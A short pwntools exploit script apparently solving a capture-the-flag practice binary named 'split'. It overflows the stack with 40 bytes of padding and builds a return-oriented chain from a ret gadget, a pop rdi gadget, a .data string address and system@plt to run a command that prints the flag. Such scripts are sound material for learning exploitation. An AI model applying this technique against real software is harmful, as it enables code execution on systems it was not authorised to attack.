from pwn import *

binary= './split'
context.log_level='debug'
elf = context.binary = ELF(binary)

p = process(binary)
system_plt=elf.symbols['system']
print(hex(system_plt))
payload=b"A"*40 # padding
payload+=p64(0x000000000040053e)# ret gad
payload+=p64(0x00000000004007c3)#pop rdi ;ret gadget
payload+=p64(0x601060)# cat flag .data
payload+=p64(system_plt)# system@plt

p.recvuntil(b'>')
p.sendline(payload)
p.recv()
p.interactive()
